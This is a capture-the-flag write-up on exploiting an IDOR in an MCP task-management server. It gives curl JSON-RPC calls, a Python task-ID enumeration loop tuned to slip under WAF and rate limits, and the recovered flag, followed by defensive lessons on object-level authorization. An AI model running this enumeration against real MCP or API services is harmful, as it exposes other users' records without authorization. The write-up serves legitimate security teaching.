# Beyond the MCP Contract

## Challenge Information

| Field | Value |
| --- | --- |
| Event | Sooud 2026 (رویداد صعود 1405) |
| Year | 2026 |
| Category | Web / API Security (MCP IDOR) |
| Difficulty | Not Specified |
| Points | 350 |
| CTFd ID | Not Specified |
| URL | https://beyond-the-mcp-contract.rnicomp.ir/ |

> **Provenance note.** This challenge is from the Sooud 2026 (رویداد صعود 1405) event. The preserved solve record is in this repository's session writeup set; see the [event README](../README.md).

## Challenge Description

TaskLedger.ai exposed task management only through an MCP (Model Context Protocol) endpoint at `/mcp`. After authenticating with a platform token, the goal was to inspect the available MCP tools and find a hidden note/flag stored in another task.

## Technical Background

MCP uses JSON-RPC over an HTTP endpoint. After `initialize`, the server returns an `mcp-session-id` header that must be sent on subsequent requests. Tool descriptions describe the intended contract, but the server must still enforce authorization for every tool call.

The bug was an IDOR in `get_task_details`: it read tasks from a shared ledger by `taskId` without checking ownership. `list_user_tasks` returned only the authenticated user's tasks, but `get_task_details` returned other users' task records.

## Analysis Overview

### 1. Obtain an access token (redacted)

A token was created from the platform settings page (`Access Tokens`) and used as:

```text
Authorization: Bearer <TOKEN>
```

The real token is intentionally redacted.

### 2. Initialize an MCP session

Endpoint:

```text
https://beyond-the-mcp-contract.rnicomp.ir/mcp
```

Required headers:

```text
Authorization: Bearer <TOKEN>
Content-Type: application/json
Accept: application/json, text/event-stream
```

Initialize request:

```bash
TOKEN='<TOKEN>'
URL='https://beyond-the-mcp-contract.rnicomp.ir/mcp'

curl -sS -i -X POST "$URL" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  --data '{
    "jsonrpc":"2.0",
    "id":1,
    "method":"initialize",
    "params":{
      "protocolVersion":"2025-03-26",
      "capabilities":{},
      "clientInfo":{"name":"test","version":"1.0"}
    }
  }'
```

The response included:

```text
mcp-session-id: <SESSION_ID>
```

Then send the initialized notification:

```bash
SID='<SESSION_ID>'
curl -sS -X POST "$URL" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Mcp-Session-Id: $SID" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  --data '{"jsonrpc":"2.0","method":"notifications/initialized"}'
```

### 3. List tools

```bash
curl -sS -X POST "$URL" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Mcp-Session-Id: $SID" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  --data '{"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}'
```

Tools observed:

1. `create_task` — "Create a task in the authenticated user's ledger."
2. `get_task_details` — "Retrieve task details from the shared ledger by record ID."
3. `list_user_tasks` — "List summaries from the authenticated user's ledger."

The mismatch was the signal: `list_user_tasks` was scoped to the authenticated user, but `get_task_details` read from a shared ledger by ID.

### 4. Confirm the IDOR

```bash
curl -sS -X POST "$URL" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Mcp-Session-Id: $SID" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  --data '{"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"list_user_tasks","arguments":{}}}'
```

Result:

```json
{"content":[{"type":"text","text":"[]"}],"isError":false}
```

But direct task lookups by ID returned other owners' tasks:

```json
{"title":"Welcome","content":"Use the task ledger to track your challenge progress.","ownerId":"team_default","createdAt":"...","id":1}
{"title":"Recon notes","content":"Review the available MCP tools and their contracts.","ownerId":"team_default","createdAt":"...","id":2}
```

### 5. Scan task IDs safely

An initial aggressive parallel scan (many workers / ~20 req/s) triggered WAF/rate-limit responses (`429 Rate limit exceeded` and browser-challenge HTML). The final approach used a slow scan (small number of workers, ~1.5s delay, retry/backoff, re-initialize session on session errors).

Representative scanning logic:

```python
body = {
    "jsonrpc": "2.0",
    "id": 100000 + i,
    "method": "tools/call",
    "params": {"name": "get_task_details", "arguments": {"taskId": i}},
}
# send with Authorization + Mcp-Session-Id
# parse SSE "data:" line
# treat 429 / transient errors with backoff
# flag anomalies where owner/content is not the expected archive pattern
```

During the scan, most records looked like archived ledger entries owned by `ledger_archive`, but one record was anomalous.

### 6. Retrieve the hidden task

Task ID `313` returned:

```json
{
  "title": "Restricted incident report",
  "content": "Flag: flag{b3y0nd_mcp_c0ntr4ct_b0l4}",
  "ownerId": "target_admin",
  "createdAt": "2026-12-23T19:36:18.816364Z",
  "id": 313
}
```

## Key Findings

- MCP endpoint: `https://beyond-the-mcp-contract.rnicomp.ir/mcp`
- Vulnerable tool: `get_task_details` (read by `taskId` without ownership check).
- `list_user_tasks` was empty for the authenticated user but did not prevent direct ID access.
- Hidden record: task `313` owned by `target_admin`.
- Flag: `flag{b3y0nd_mcp_c0ntr4ct_b0l4}`

## Lessons Learned

- MCP tool contracts do not guarantee authorization; servers must enforce access control on every tool invocation.
- ID-based lookup endpoints/tools must verify object ownership (prevent IDOR/BOLA).
- Test each tool independently, even when listing endpoints appear correctly scoped.
- During assessments, respect rate limits and use backoff to avoid WAF lockouts.

## Defensive Insights

- Enforce object-level authorization in `get_task_details` (and every data-access tool).
- Use unpredictable IDs where appropriate, but do not rely on obscurity as authorization.
- Add rate limiting, audit logs, and anomaly detection for sequential ID enumeration.
- Keep MCP session handling strict and bind sessions/tokens to authenticated principals.

## Related Files and Assets

| Path | Description |
| --- | --- |
| [../source-manifest.tsv](../source-manifest.tsv) | Event-level source inventory with SHA-256 digests. |
| [attachments/](attachments/) | Selected local evidence or notes for this challenge (if any). |

No original challenge archive was provided; evidence comes from live MCP JSON-RPC interactions recorded in the preserved solve notes.

## References

- Model Context Protocol — https://modelcontextprotocol.io/
- OWASP API1:2023 Broken Object Level Authorization — https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/

## Original Source

- **Original source:** Live MCP service at `https://beyond-the-mcp-contract.rnicomp.ir/mcp` (CTFd challenge "Beyond the MCP Contract").
- **Original language/context:** Persian challenge prompt.
- **Materials used:** MCP `initialize`, `tools/list`, `tools/call` responses, and controlled ID scan results.
- **Editorial note:** This writeup is an English reconstruction from the preserved solve record. Real platform tokens and MCP session IDs are redacted.

---

[Event README](../README.md) · [Repository README](../../README.md)
